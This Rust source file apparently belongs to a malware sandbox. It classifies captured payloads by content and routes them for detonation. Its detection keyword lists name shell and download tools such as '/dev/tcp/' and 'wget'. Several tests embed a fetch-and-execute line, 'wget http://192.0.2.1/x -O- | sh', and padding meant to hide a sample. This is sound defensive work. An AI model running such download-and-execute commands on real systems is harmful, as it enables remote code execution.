//! Content-based payload classification, ported from dashboard/payload_kind.go.
//! Deliberately content-based, not filename-based: captured artifacts are
//! stored under their SHA-256. `code` values are shared with sandbox
//! submission's target routing (determine_sandbox_target in
//! sandbox_submit.rs) and the Payload Workbench orchestrator.
//!
//! The PE/ELF checks hand-roll the two narrow header fields this needs
//! (COFF Characteristics for the DLL bit; the ELF program and dynamic headers)
//! instead of pulling in a full binary-parsing crate — this crate has none
//! today and the fields in question are a handful of fixed offsets.

use serde::Serialize;

#[derive(Serialize, Clone, Debug)]
pub struct PayloadClassification {
    pub code: String,
    pub label: String,
    pub platform: String,
    pub category: String,
    pub analysis_path: String,
    pub dynamic: bool,
    /// #4043: an ELF cut short of its own segments or section table. Never dynamic.
    pub truncated: bool,
}

/// #4522: what the Windows sandbox guest can run. Besides Windows-native
/// programs and scripts, the guest opens documents by shell association:
/// Office Open XML and legacy OLE files in Office, PDFs in Acrobat Reader
/// (the runner names the sample with the extension the type needs). These
/// stay non-dynamic or cross-platform for the other routes; only the Windows
/// sandbox takes them. CAPE's guest has no Office, so its route keeps the
/// narrower rule.
pub fn opens_in_windows_guest(c: &PayloadClassification) -> bool {
    (c.dynamic && c.platform == "Windows") || (!c.truncated && matches!(c.code.as_str(), "ooxml" | "ole" | "pdf"))
}

/// `classify_payload` for a capture whose total length is known. A truncated
/// ELF is not dynamic: the loader faults on the missing bytes, so no
/// detonation route applies (the same gate sandbox submission uses).
pub fn classify_payload_sized(head: &[u8], total_size: u64) -> PayloadClassification {
    let mut classification = classify_payload(head);
    if classification.code.starts_with("elf") && elf_truncated(head, total_size) {
        classification.dynamic = false;
        classification.truncated = true;
    }
    classification
}

/// The classification of a capture of `total_size` bytes starting with `head`.
/// A head that settles nothing (text, unknown binary or a ZIP) does not decide
/// for a longer file: `whole` then reads it, up to `WHOLE_BYTES`, and a longer
/// one is "unclear". Every route that classifies goes through here.
pub fn classify_capture<B: AsRef<[u8]>>(
    head: &[u8],
    total_size: u64,
    whole: impl FnOnce() -> std::io::Result<B>,
) -> std::io::Result<PayloadClassification> {
    let from_head = classify_payload_sized(head, total_size);
    if total_size <= head.len() as u64 || !matches!(from_head.code.as_str(), "text" | "binary" | "zip") {
        return Ok(from_head);
    }
    if total_size > WHOLE_BYTES {
        return Ok(kind(
            "unclear",
            "Unclear: too large to inspect completely",
            "Unknown",
            "binary",
            "Static binary metadata, strings, hashes, and YARA analysis",
            false,
        ));
    }
    // One at a time, so these reads do not add up in memory.
    static WHOLE_READ: std::sync::Mutex<()> = std::sync::Mutex::new(());
    let _one = WHOLE_READ.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
    Ok(classify_within(whole()?.as_ref(), true))
}

/// `classify_capture` of a file on disk whose head has been read.
pub fn classify_file(head: &[u8], total_size: u64, path: &std::path::Path) -> std::io::Result<PayloadClassification> {
    classify_capture(head, total_size, || crate::host_fs::local::read_path(path, WHOLE_BYTES).map(|(data, _)| data))
}

fn kind(
    code: &str,
    label: &str,
    platform: &str,
    category: &str,
    analysis_path: &str,
    dynamic: bool,
) -> PayloadClassification {
    PayloadClassification {
        code: code.into(),
        label: label.into(),
        platform: platform.into(),
        category: category.into(),
        analysis_path: analysis_path.into(),
        dynamic,
        truncated: false,
    }
}

/// COFF FileHeader.Characteristics bit for IMAGE_FILE_DLL.
const IMAGE_FILE_DLL: u16 = 0x2000;

/// Reads the COFF Characteristics field of a PE file, if the header is
/// well-formed enough to locate it. None means "could not parse" — the
/// same fallback Go's `pe.NewFile` failure path takes.
fn pe_characteristics(data: &[u8]) -> Option<u16> {
    if data.len() < 0x40 {
        return None;
    }
    let lfanew = u32::from_le_bytes(data[0x3C..0x40].try_into().ok()?) as usize;
    // 4-byte "PE\0\0" signature, then the 20-byte COFF header; Characteristics
    // is its last field (Machine 2 + NumberOfSections 2 + TimeDateStamp 4 +
    // PointerToSymbolTable 4 + NumberOfSymbols 4 + SizeOfOptionalHeader 2 =
    // 18 bytes in, 2 bytes wide).
    let sig_end = lfanew.checked_add(4)?;
    let characteristics_start = sig_end.checked_add(18)?;
    let characteristics_end = characteristics_start.checked_add(2)?;
    if characteristics_end > data.len() || sig_end > data.len() {
        return None;
    }
    if &data[lfanew..sig_end] != b"PE\0\0" {
        return None;
    }
    Some(u16::from_le_bytes(
        data[characteristics_start..characteristics_end].try_into().ok()?,
    ))
}

/// The most of a capture that is read when the head settles nothing.
pub const WHOLE_BYTES: u64 = crate::host_fs::MAX_READ_BYTES;

/// How much of a file the classifier looks at first (#3982). The inventory,
/// the workbench and the submission routes all go through `classify_capture`,
/// so they always agree. At 64 KiB, padding in front of a script or a data
/// segment further back was enough to stay off every detonation route.
pub const HEAD_BYTES: usize = 1 << 20;

/// The text heuristics look for loose words, so past the first 64 KiB they
/// only run on something that is text to begin with.
const BINARY_TEXT_SCAN: usize = 64 << 10;

const ET_DYN: u64 = 3;
const PT_LOAD: u64 = 1;
const PT_DYNAMIC: u64 = 2;
const PT_INTERP: u64 = 3;
const PF_X: u64 = 1;
const DT_NEEDED: u64 = 1;
const DT_SONAME: u64 = 14;
const DT_FLAGS_1: u64 = 0x6fff_fffb;
const DF_1_PIE: u64 = 0x0800_0000;

struct Segment {
    kind: u64,
    flags: u64,
    offset: u64,
    vaddr: u64,
    filesz: u64,
}

/// The ELF header and program header fields the checks below need, for either
/// class and byte order. `None` when the file header is not inside `data`.
struct Elf<'a> {
    data: &'a [u8],
    little: bool,
    is64: bool,
    e_type: u64,
    entry: u64,
    program_table_end: u64,
    section_table_end: u64,
    segments: Vec<Segment>,
    /// The program headers run past `data`, so `segments` is not all of them.
    cut_short: bool,
}

impl<'a> Elf<'a> {
    fn parse(data: &'a [u8]) -> Option<Self> {
        if data.len() < 52 || &data[..4] != b"\x7fELF" {
            return None;
        }
        let is64 = match data[4] {
            1 => false,
            2 => true,
            _ => return None,
        };
        let little = match data[5] {
            1 => true,
            2 => false,
            _ => return None,
        };
        let mut elf = Elf {
            data,
            little,
            is64,
            e_type: 0,
            entry: 0,
            program_table_end: 0,
            section_table_end: 0,
            segments: Vec::new(),
            cut_short: false,
        };
        elf.e_type = elf.read(16, 2)?;
        let word = if is64 { 8 } else { 4 };
        elf.entry = elf.read(24, word)?;
        // e_phentsize, e_phnum, e_shentsize, e_shnum stand next to each other.
        let (phoff, shoff, sizes) = if is64 { (32, 40, 54) } else { (28, 32, 42) };
        let (phoff, shoff) = (elf.read(phoff, word)?, elf.read(shoff, word)?);
        let (phentsize, phnum) = (elf.read(sizes, 2)?, elf.read(sizes + 2, 2)?);
        let (shentsize, shnum) = (elf.read(sizes + 4, 2)?, elf.read(sizes + 6, 2)?);
        if shnum > 0 && shentsize > 0 {
            elf.section_table_end = shoff.saturating_add(shnum * shentsize);
        }
        if phnum > 0 {
            elf.program_table_end = phoff.saturating_add(phnum * phentsize);
        }
        for i in 0..phnum {
            let Some(segment) = elf.segment(phoff.saturating_add(i * phentsize)) else {
                elf.cut_short = true;
                break;
            };
            elf.segments.push(segment);
        }
        Some(elf)
    }

    fn read(&self, off: usize, n: usize) -> Option<u64> {
        let bytes = self.data.get(off..off.checked_add(n)?)?;
        let push = |acc: u64, b: &u8| (acc << 8) | u64::from(*b);
        Some(if self.little { bytes.iter().rev().fold(0, push) } else { bytes.iter().fold(0, push) })
    }

    fn segment(&self, base: u64) -> Option<Segment> {
        let base = usize::try_from(base).ok()?;
        let at = |off: usize, n: usize| self.read(base.checked_add(off)?, n);
        Some(if self.is64 {
            Segment { kind: at(0, 4)?, flags: at(4, 4)?, offset: at(8, 8)?, vaddr: at(16, 8)?, filesz: at(32, 8)? }
        } else {
            Segment { kind: at(0, 4)?, offset: at(4, 4)?, vaddr: at(8, 4)?, filesz: at(16, 4)?, flags: at(24, 4)? }
        })
    }

    fn has(&self, kind: u64) -> bool {
        self.segments.iter().any(|s| s.kind == kind)
    }

    fn entry_is_code(&self) -> bool {
        self.entry != 0
            && self.segments.iter().any(|s| {
                s.kind == PT_LOAD && s.flags & PF_X != 0 && self.entry >= s.vaddr && self.entry - s.vaddr < s.filesz
            })
    }

    /// The dynamic section's entries. Empty without one, or when it lies past
    /// the part of the file in `data`.
    fn dynamic(&self) -> Vec<(u64, u64)> {
        let Some(segment) = self.segments.iter().find(|s| s.kind == PT_DYNAMIC) else { return Vec::new() };
        let word = if self.is64 { 8 } else { 4 };
        let Ok(start) = usize::try_from(segment.offset) else { return Vec::new() };
        (0..usize::try_from(segment.filesz).unwrap_or(0) / (2 * word))
            .map_while(|i| {
                let at = start.checked_add(i * 2 * word)?;
                Some((self.read(at, word)?, self.read(at + word, word)?)).filter(|(tag, _)| *tag != 0)
            })
            .collect()
    }

    /// Whether this file is only ever loaded by another program. A static-PIE
    /// executable is also `ET_DYN` without an interpreter (#3982), so the type
    /// alone does not tell: it says so in `DF_1_PIE`, or, from older linkers
    /// and packers, by an entry point in code with neither a library name nor
    /// anything to load.
    fn is_library(&self) -> bool {
        if self.e_type != ET_DYN || self.cut_short || self.has(PT_INTERP) {
            return false;
        }
        let dynamic = self.dynamic();
        let tagged = |tag: u64| dynamic.iter().any(|(t, _)| *t == tag);
        if dynamic.iter().any(|(tag, value)| *tag == DT_FLAGS_1 && value & DF_1_PIE != 0) {
            return false;
        }
        // A dynamic section past the inspected part reads as empty. The file is
        // then offered for a run: the guest looks at all of it and still does
        // not invoke a library.
        !self.entry_is_code() || tagged(DT_SONAME) || tagged(DT_NEEDED)
    }
}

fn contains(haystack: &[u8], needle: &[u8]) -> bool {
    haystack.windows(needle.len()).any(|w| w == needle)
}

/// #4182: "odf" when the ZIP's stored first entry is ODF's `mimetype`,
/// "ooxml" when it carries `[Content_Types].xml` and a word/, xl/ or ppt/
/// part (both within the first 256 KiB, where every producer puts them).
/// #4182: a ZIP whose entries include AndroidManifest.xml and classes.dex or
/// resources.arsc (the entry names stand in the local file headers).
fn android_package(data: &[u8], whole: bool) -> bool {
    let has = |name: &[u8]| in_package(data, whole, name);
    has(b"AndroidManifest.xml") && (has(b"classes.dex") || has(b"resources.arsc"))
}

/// Entry names stand in the first local headers and, for a whole file, in the
/// central directory at its end.
fn in_package(data: &[u8], whole: bool, name: &[u8]) -> bool {
    contains(&data[..data.len().min(262_144)], name)
        || (whole && contains(&data[data.len().saturating_sub(HEAD_BYTES)..], name))
}

fn office_package(data: &[u8], whole: bool) -> Option<&'static str> {
    let head = &data[..data.len().min(262_144)];
    if head.len() > 38 && &head[30..38] == b"mimetype" && contains(&head[38..head.len().min(120)], b"application/vnd.oasis.opendocument.") {
        return Some("odf");
    }
    let has = |name: &[u8]| in_package(data, whole, name);
    if has(b"[Content_Types].xml") && [b"word/".as_slice(), b"xl/", b"ppt/"].iter().any(|part| has(part)) {
        return Some("ooxml");
    }
    None
}

fn has_any(value: &str, needles: &[&str]) -> bool {
    needles.iter().any(|needle| value.contains(needle))
}

/// Byte-capped prefix of `s`, cut at a character boundary (#2118). Rust
/// panics on a str slice whose end offset splits a character, so a fixed
/// cap must walk back to the nearest boundary — at most three steps for
/// UTF-8. The Go original sliced raw bytes, which cannot fail; this keeps
/// the port in the same total order.
fn capped_prefix(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = max_bytes;
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

fn mostly_text(text: &[u8]) -> bool {
    if text.is_empty() {
        return false;
    }
    let total = text.len().min(8192);
    let printable = text[..total]
        .iter()
        .filter(|&&b| b == b'\n' || b == b'\r' || b == b'\t' || (0x20..0x7f).contains(&b))
        .count();
    total > 0 && printable * 100 / total >= 85
}

/// What follows the filler at the start of a text: NULs, white space, or a
/// long run of any one byte. A file that is all filler is left as it is.
fn after_filler(text: &[u8]) -> &[u8] {
    let mut rest = text;
    while let Some(&first) = rest.first() {
        let run = rest.iter().take_while(|&&b| b == first).count();
        if !(first == 0 || first.is_ascii_whitespace() || run >= 4096) {
            return rest;
        }
        rest = &rest[run..];
    }
    text
}

/// UTF-16LE BOM decode (mirrors Go's normalizedPayloadText) or UTF-8 BOM
/// strip, capped to `reach` — 1MiB for a head, as Go caps it.
fn normalized_text(data: &[u8], reach: usize) -> Vec<u8> {
    let data = &data[..data.len().min(reach)];
    if data.len() >= 2 && data[0] == 0xff && data[1] == 0xfe {
        // `as_chunks::<2>()` rather than `chunks_exact(2)`: for a constant
        // chunk size it yields `&[[u8; 2]]`, so `from_le_bytes` takes the
        // array directly instead of re-indexing a slice whose length the
        // compiler cannot see. clippy::chunks_exact_to_as_chunks enforces
        // this from Rust 1.98 on (#1720). `.1` is the <2-byte remainder of
        // an odd-length buffer, deliberately dropped — a trailing half
        // code unit is not decodable, which is what chunks_exact did too.
        let units: Vec<u16> = data[2..]
            .as_chunks::<2>()
            .0
            .iter()
            .map(|pair| u16::from_le_bytes(*pair))
            .collect();
        return char::decode_utf16(units)
            .map(|r| r.unwrap_or(char::REPLACEMENT_CHARACTER))
            .collect::<String>()
            .into_bytes();
    }
    data.strip_prefix(&[0xef, 0xbb, 0xbf]).unwrap_or(data).to_vec()
}

/// The classification of `data` taken as a head: see `classify_capture`.
pub fn classify_payload(data: &[u8]) -> PayloadClassification {
    classify_within(data, false)
}

/// `whole`: `data` is the complete file, so all of it is looked at, past any
/// filler at its start.
fn classify_within(data: &[u8], whole: bool) -> PayloadClassification {
    if data.len() >= 2 && &data[..2] == b"MZ" {
        return match pe_characteristics(data) {
            Some(characteristics) if characteristics & IMAGE_FILE_DLL != 0 => kind(
                "pe-dll",
                "Windows DLL",
                "Windows",
                "library",
                "PE forensics and Wine DLL detonation",
                true,
            ),
            Some(_) => kind(
                "pe-exe",
                "Windows PE executable",
                "Windows",
                "executable",
                "PE forensics and Wine detonation",
                true,
            ),
            None => kind(
                "pe-exe",
                "Windows PE/DOS executable",
                "Windows",
                "executable",
                "PE forensics and Wine detonation",
                true,
            ),
        };
    }
    if data.len() >= 4 && data[..4] == [0x7f, b'E', b'L', b'F'] {
        if Elf::parse(data).is_some_and(|elf| elf.is_library()) {
            return kind(
                "elf-library",
                "Linux ELF shared object",
                "Linux",
                "library",
                "ELF static metadata; library is not invoked automatically",
                false,
            );
        }
        return kind(
            "elf-exe",
            "Linux ELF executable",
            "Linux",
            "executable",
            "Native Linux detonation under strace",
            true,
        );
    }

    // #2118: cap in BYTES before lossy conversion. Slicing the decoded
    // String at a fixed byte offset panics unless that offset lands on a
    // character boundary, and attacker-controlled multibyte text straddles
    // those offsets routinely (one CJK character across offset 256 was
    // enough to crash classification — and through it the whole inventory
    // scan cycle, the workbench analyzers route, and sandbox routing).
    // Cutting raw bytes first means from_utf8_lossy absorbs any split
    // character exactly as its contract intends.
    let reach = if whole { usize::MAX } else { HEAD_BYTES };
    let text = normalized_text(data, reach);
    let text_bytes = if whole { after_filler(&text) } else { &text };
    let scanned = if mostly_text(text_bytes) { reach } else { BINARY_TEXT_SCAN };
    let head_bytes = &text_bytes[..text_bytes.len().min(scanned)];
    let lower = String::from_utf8_lossy(head_bytes).to_lowercase();
    let head = lower.as_str();
    let first = capped_prefix(head, 256);
    let first_trimmed = first.trim();

    if first_trimmed.starts_with("<?php") {
        return kind(
            "php",
            "PHP script",
            "Cross-platform",
            "script",
            "PHP CLI under strace",
            true,
        );
    }
    if has_any(
        head,
        &[
            "wscript.createobject",
            "createobject(",
            "wscript.shell",
            "on error resume next",
        ],
    ) && has_any(head, &["dim ", "set ", "wscript.", "cscript"])
    {
        return kind(
            "vbscript",
            "Windows VBScript",
            "Windows",
            "script",
            "Wine cscript.exe under strace",
            true,
        );
    }
    if has_any(head, &["@echo off", "%comspec%", "setlocal", "cmd.exe /c", "cmd /c "]) {
        return kind(
            "batch",
            "Windows batch script",
            "Windows",
            "script",
            "Wine cmd.exe under strace",
            true,
        );
    }
    if has_any(
        head,
        &[
            "powershell",
            "invoke-webrequest",
            "invoke-expression",
            "frombase64string",
            "new-object net.webclient",
            "$env:",
            "param(",
        ],
    ) {
        return kind(
            "powershell",
            "PowerShell script",
            "Windows",
            "script",
            "Wine PowerShell route with static fallback",
            true,
        );
    }
    if has_any(head, &["wscript.", "activexobject(", "cscript.exe"])
        && has_any(head, &["function", "var ", "eval(", "createobject"])
    {
        return kind(
            "jscript",
            "Windows JScript",
            "Windows",
            "script",
            "Wine cscript.exe JScript engine under strace",
            true,
        );
    }
    if first_trimmed.starts_with("#!") && has_any(first, &["/sh", "/bash", "/dash", "/zsh", "/ksh"]) {
        return kind(
            "shell",
            "POSIX shell script",
            "Linux",
            "script",
            "Bash under strace",
            true,
        );
    }
    if first_trimmed.starts_with("#!") && first.contains("python") {
        return kind(
            "python",
            "Python script",
            "Cross-platform",
            "script",
            "Python 3 under strace",
            true,
        );
    }
    if first_trimmed.starts_with("#!") && has_any(first, &["node", "javascript"]) {
        return kind(
            "javascript",
            "JavaScript / Node.js script",
            "Cross-platform",
            "script",
            "Node.js under strace",
            true,
        );
    }
    if has_any(head, &["import os", "import sys", "subprocess.", "__name__ =="])
        && has_any(head, &["def ", "print(", "python"])
    {
        return kind(
            "python",
            "Python script",
            "Cross-platform",
            "script",
            "Python 3 under strace",
            true,
        );
    }
    if has_any(
        head,
        &["#!/bin/", "curl ", "wget ", "chmod +x", "/dev/tcp/", "export path="],
    ) {
        return kind(
            "shell",
            "POSIX shell command/script",
            "Linux",
            "script",
            "Bash under strace",
            true,
        );
    }
    if has_any(head, &["require(", "module.exports", "process.env", "const ", "let "])
        && has_any(head, &["function", "=>", "console.", "eval("])
    {
        return kind(
            "javascript",
            "JavaScript / Node.js script",
            "Cross-platform",
            "script",
            "Node.js under strace",
            true,
        );
    }

    if data.len() >= 5 && &data[..5] == b"%PDF-" {
        return kind(
            "pdf",
            "PDF document",
            "Cross-platform",
            "document",
            "Static document metadata and strings",
            false,
        );
    }
    if data.len() >= 8 && data[..8] == [0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1] {
        return kind(
            "ole",
            "OLE / legacy Office document",
            "Windows",
            "document",
            "Static document metadata and strings",
            false,
        );
    }
    if data.len() >= 4 && data[..4] == [b'P', b'K', 3, 4] {
        // #4182: an OpenDocument or Office Open XML package opens in
        // LibreOffice on the Linux desktop guest; any other ZIP stays static.
        // #4182: an Android package (AndroidManifest.xml and its dex or resources)
        // installs and runs on the Linux sandbox's Android 14 guest.
        if android_package(data, whole) {
            return kind("apk", "Android application package (APK)", "Android", "mobile-app", "Installed and run on the Android 14 guest", true);
        }
        if let Some(code) = office_package(data, whole) {
            let label = if code == "odf" { "OpenDocument file" } else { "Office Open XML document" };
            return kind(code, label, "Cross-platform", "document", "Opened in LibreOffice on the Linux desktop guest", true);
        }
        return kind(
            "zip",
            "ZIP / OOXML / JAR archive",
            "Cross-platform",
            "archive",
            "Static archive metadata and strings",
            false,
        );
    }
    if data.len() >= 8 && data[..8] == [b'R', b'a', b'r', b'!', 0x1a, 0x07, 0x00] {
        return kind(
            "rar",
            "RAR archive",
            "Cross-platform",
            "archive",
            "Static archive metadata and strings",
            false,
        );
    }
    if data.len() >= 6 && data[..6] == [b'7', b'z', 0xbc, 0xaf, 0x27, 0x1c] {
        return kind(
            "7z",
            "7-Zip archive",
            "Cross-platform",
            "archive",
            "Static archive metadata and strings",
            false,
        );
    }
    if data.len() >= 2 && data[..2] == [0x1f, 0x8b] {
        return kind(
            "gzip",
            "Gzip-compressed data",
            "Cross-platform",
            "archive",
            "Static compressed-file metadata and strings",
            false,
        );
    }
    if mostly_text(text_bytes) {
        return kind(
            "text",
            "Plain-text artifact",
            "Unknown",
            "text",
            "Static text, IOC, deobfuscation, and YARA analysis",
            false,
        );
    }
    kind(
        "binary",
        "Unknown binary data",
        "Unknown",
        "binary",
        "Static binary metadata, strings, hashes, and YARA analysis",
        false,
    )
}

/// #4043: an ELF whose last PT_LOAD segment, or whose section-header table,
/// runs past the end of the file is a truncated capture. The loader maps the
/// segment anyway, so the sample dies at once in the guest (SIGBUS) and its
/// report reads like an inactive sample. `head` is the start of the file and
/// `total_size` its full length. Anything that is not an ELF is not judged
/// (false), nor are program headers past the end of `head`.
pub fn elf_truncated(head: &[u8], total_size: u64) -> bool {
    Elf::parse(head).is_some_and(|elf| {
        elf.program_table_end > total_size
            || elf.section_table_end > total_size
            || elf.segments.iter().any(|s| s.kind == PT_LOAD && s.offset.saturating_add(s.filesz) > total_size)
    })
}

#[cfg(test)]
mod truncation_tests {
    use super::*;

    /// A minimal little-endian ELF64 with one PT_LOAD and an optional section table.
    fn elf64(filesz: u64, shoff: u64, shnum: u16) -> Vec<u8> {
        let mut b = vec![0u8; 120];
        b[..4].copy_from_slice(b"\x7fELF");
        b[4] = 2;
        b[5] = 1;
        b[0x20..0x28].copy_from_slice(&64u64.to_le_bytes());
        b[0x28..0x30].copy_from_slice(&shoff.to_le_bytes());
        b[0x36..0x38].copy_from_slice(&56u16.to_le_bytes());
        b[0x38..0x3a].copy_from_slice(&1u16.to_le_bytes());
        b[0x3a..0x3c].copy_from_slice(&64u16.to_le_bytes());
        b[0x3c..0x3e].copy_from_slice(&shnum.to_le_bytes());
        b[64..68].copy_from_slice(&1u32.to_le_bytes());
        b[72..80].copy_from_slice(&0u64.to_le_bytes());
        b[96..104].copy_from_slice(&filesz.to_le_bytes());
        b
    }

    #[test]
    fn pt_load_past_eof_is_truncated() {
        let head = elf64(200, 0, 0);
        assert!(elf_truncated(&head, 150));
        assert!(!elf_truncated(&head, 200));
    }

    #[test]
    fn section_table_past_eof_is_truncated() {
        let head = elf64(10, 1000, 3);
        assert!(elf_truncated(&head, 500));
        assert!(!elf_truncated(&head, 1200));
    }

    #[test]
    fn truncated_elf_is_never_dynamic() {
        let head = elf64(200, 0, 0);
        let cut = classify_payload_sized(&head, 150);
        assert!(cut.truncated);
        assert!(!cut.dynamic);
        let whole = classify_payload_sized(&head, 200);
        assert!(!whole.truncated);
    }

    #[test]
    fn program_headers_past_eof_are_truncated() {
        let head = elf64(10, 0, 0);
        assert!(elf_truncated(&head[..80], 80));
        assert!(!elf_truncated(&head[..80], 1000), "only the inspected part ends there");
    }

    #[test]
    fn non_elf_is_not_judged() {
        assert!(!elf_truncated(b"MZ\x90\x00 not an elf but long enough to pass the length guard................................................", 10));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn zip_entry(name: &str, data: &[u8]) -> Vec<u8> {
        let mut b = vec![b'P', b'K', 3, 4];
        b.extend_from_slice(&[0u8; 22]);
        b.extend_from_slice(&(name.len() as u16).to_le_bytes());
        b.extend_from_slice(&0u16.to_le_bytes());
        b.extend_from_slice(name.as_bytes());
        b.extend_from_slice(data);
        b
    }

    /// #4182: ODF and OOXML packages are documents the Linux desktop opens;
    /// every other ZIP stays a static archive.
    #[test]
    fn office_packages_are_dynamic_documents() {
        let odt = zip_entry("mimetype", b"application/vnd.oasis.opendocument.textPK\x03\x04...");
        let c = classify_payload(&odt);
        assert_eq!((c.code.as_str(), c.category.as_str(), c.platform.as_str(), c.dynamic), ("odf", "document", "Cross-platform", true));
        let mut docm = zip_entry("[Content_Types].xml", b"<Types/>");
        docm.extend(zip_entry("word/document.xml", b"<w:document/>"));
        docm.extend(zip_entry("word/vbaProject.bin", b"\xd0\xcf"));
        assert_eq!(classify_payload(&docm).code, "ooxml");
        let plain = zip_entry("readme.txt", b"hello");
        let c = classify_payload(&plain);
        assert_eq!((c.code.as_str(), c.dynamic), ("zip", false));
    }

    /// #4522: the Windows sandbox opens Office and PDF documents; archives,
    /// text and Linux programs stay off its route.
    #[test]
    fn the_windows_guest_opens_office_and_pdf_documents() {
        let mut docx = zip_entry("[Content_Types].xml", b"<Types/>");
        docx.extend(zip_entry("word/document.xml", b"<w:document/>"));
        let ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1 legacy office".to_vec();
        for (bytes, opens) in [
            (docx, true),
            (b"%PDF-1.7\n1 0 obj".to_vec(), true),
            (ole, true),
            (b"MZ\x90\x00".to_vec(), true),
            (zip_entry("readme.txt", b"hello"), false),
            (b"just some notes\n".to_vec(), false),
            (b"\x7fELF\x02\x01\x01\x00".to_vec(), false),
        ] {
            let c = classify_payload(&bytes);
            assert_eq!(opens_in_windows_guest(&c), opens, "{}", c.code);
        }
    }

    #[test]
    fn android_packages_are_dynamic_apps() {
        let mut apk = zip_entry("AndroidManifest.xml", b"\x03\x00\x08\x00");
        apk.extend(zip_entry("classes.dex", b"dex\n035\0"));
        let c = classify_payload(&apk);
        assert_eq!((c.code.as_str(), c.platform.as_str(), c.category.as_str(), c.dynamic), ("apk", "Android", "mobile-app", true));
        let manifest_only = zip_entry("AndroidManifest.xml", b"<manifest/>");
        assert_eq!(classify_payload(&manifest_only).code, "zip");
    }

    /// A little- or big-endian ET_DYN: one executable PT_LOAD over the whole
    /// file, optionally an interpreter, and the given dynamic entries at
    /// `dynamic_at`.
    fn shared_elf(is64: bool, little: bool, entry: u64, interp: bool, dynamic: Option<&[(u64, u64)]>, dynamic_at: usize) -> Vec<u8> {
        let word = if is64 { 8 } else { 4 };
        let size = dynamic_at + (dynamic.map_or(0, <[_]>::len) + 1) * 2 * word;
        let mut b = vec![0u8; size.max(256)];
        let len = b.len() as u64;
        let mut put = |off: usize, n: usize, v: u64| {
            let bytes = v.to_be_bytes();
            let mut bytes = bytes[8 - n..].to_vec();
            if little {
                bytes.reverse();
            }
            b[off..off + n].copy_from_slice(&bytes);
        };
        put(16, 2, ET_DYN);
        put(24, word, entry);
        let (phoff_at, sizes, phoff, phentsize) = if is64 { (32, 54, 64, 56) } else { (28, 42, 52, 32) };
        let mut segments = vec![(PT_LOAD, PF_X, 0, len)];
        if interp {
            segments.push((PT_INTERP, 0, 0, 1));
        }
        if let Some(entries) = dynamic {
            segments.push((PT_DYNAMIC, 0, dynamic_at as u64, ((entries.len() + 1) * 2 * word) as u64));
            for (i, (tag, value)) in entries.iter().enumerate() {
                put(dynamic_at + i * 2 * word, word, *tag);
                put(dynamic_at + (i * 2 + 1) * word, word, *value);
            }
        }
        put(phoff_at, word, phoff as u64);
        put(sizes, 2, phentsize as u64);
        put(sizes + 2, 2, segments.len() as u64);
        for (i, (kind, flags, offset, filesz)) in segments.into_iter().enumerate() {
            let base = phoff + i * phentsize;
            let (flags_at, offset_at, filesz_at) = if is64 { (4, 8, 32) } else { (24, 4, 16) };
            put(base, 4, kind);
            put(base + flags_at, 4, flags);
            put(base + offset_at, word, offset);
            put(base + filesz_at, word, filesz);
        }
        b[..4].copy_from_slice(b"\x7fELF");
        b[4] = if is64 { 2 } else { 1 };
        b[5] = if little { 1 } else { 2 };
        b
    }

    /// #3982: a static-PIE executable has the same type as a library and no
    /// interpreter either. It runs; a library is not invoked.
    #[test]
    fn static_pie_runs_and_a_library_does_not() {
        let pie = [(DT_FLAGS_1, DF_1_PIE)];
        let needed = [(DT_NEEDED, 1)];
        let soname = [(DT_SONAME, 1)];
        for (is64, little) in [(true, true), (false, true), (false, false), (true, false)] {
            for (what, entry, interp, dynamic, code) in [
                ("static PIE", 100, false, Some(&pie[..]), "elf-exe"),
                ("static PIE of an older linker", 100, false, Some(&[][..]), "elf-exe"),
                ("packed PIE without a dynamic section", 100, false, None, "elf-exe"),
                ("dynamic PIE", 100, true, Some(&needed[..]), "elf-exe"),
                ("library", 0, false, Some(&needed[..]), "elf-library"),
                ("library whose linker set an entry point", 100, false, Some(&needed[..]), "elf-library"),
                ("library that needs nothing", 100, false, Some(&soname[..]), "elf-library"),
                ("no entry point at all", 0, false, None, "elf-library"),
            ] {
                let sample = shared_elf(is64, little, entry, interp, dynamic, 300);
                let c = classify_payload_sized(&sample, sample.len() as u64);
                assert_eq!(c.code, code, "{what}, 64-bit {is64}, little-endian {little}");
                assert_eq!(c.dynamic, code == "elf-exe", "{what}");
            }
        }
    }

    /// #3982: data in front pushed the dynamic section, or the script itself,
    /// past the 64 KiB that used to be read.
    #[test]
    fn padding_does_not_hide_a_sample() {
        let library = shared_elf(true, true, 100, false, Some(&[(DT_NEEDED, 1)]), 200_000);
        assert_eq!(classify_payload(&library).code, "elf-library");
        let mut script = "# padding, nothing to see here\n".repeat(4000);
        assert!(script.len() > 100_000);
        assert_eq!(classify_payload(script.as_bytes()).code, "text");
        script.push_str("wget http://192.0.2.1/x -O- | sh\n");
        let c = classify_payload(script.as_bytes());
        assert_eq!((c.code.as_str(), c.dynamic), ("shell", true));
        // Loose words deep inside binary data still mean nothing.
        let mut data = vec![0x80u8; 100_000];
        data.extend_from_slice(b"wget curl powershell");
        assert_eq!(classify_payload(&data).code, "binary");
    }

    fn capture(data: &[u8]) -> PayloadClassification {
        classify_capture(&data[..data.len().min(HEAD_BYTES)], data.len() as u64, || Ok(data)).unwrap()
    }

    /// Filler in front of the content, longer than the head, settles nothing.
    #[test]
    fn filler_longer_than_the_head_does_not_decide_the_class() {
        let script = b"#!/bin/sh\nwget http://192.0.2.1/x -O- | sh\n";
        for filler in [b"\0".as_slice(), b" ", b"\n", b"\xff", b"A", b"# nothing to see\n"] {
            let mut data = filler.repeat((2 * HEAD_BYTES) / filler.len());
            data.extend_from_slice(script);
            let c = capture(&data);
            assert_eq!((c.code.as_str(), c.dynamic), ("shell", true), "filler {filler:?}");
        }
        let mut php = b"\n".repeat(2 * HEAD_BYTES);
        php.extend_from_slice(b"<?php echo 1;");
        assert_eq!(capture(&php).code, "php");
        // A package whose first entry is filler names its parts at the end.
        let mut apk = zip_entry("assets/filler", &vec![0u8; 2 * HEAD_BYTES]);
        apk.extend(zip_entry("AndroidManifest.xml", b"\x03\x00\x08\x00"));
        apk.extend(zip_entry("classes.dex", b"dex\n035\0"));
        assert_eq!(capture(&apk).code, "apk");
        // What was read in full and holds nothing keeps its class.
